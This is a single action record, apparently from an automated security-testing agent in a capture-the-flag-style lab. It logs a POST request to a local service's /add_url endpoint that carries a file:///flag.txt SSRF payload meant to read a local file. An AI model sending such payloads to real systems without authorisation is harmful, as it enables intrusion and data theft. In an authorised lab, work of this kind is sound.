# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s，观察 file:///flag.txt 是否被读取；被拒则记录否定结论收口","directly_call_identifier":"ssrf_file_flagtxt","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:5003","body":"url=file%3A%2F%2F%2Fflag.txt","concurrent":1,"content-type":"application/x-www-form-urlencoded","delay-seconds":0,"https":"auto","max-body-size":2048,"method":"POST","paths":"/add_url","redirect-times":3,"timeout":10}}
```

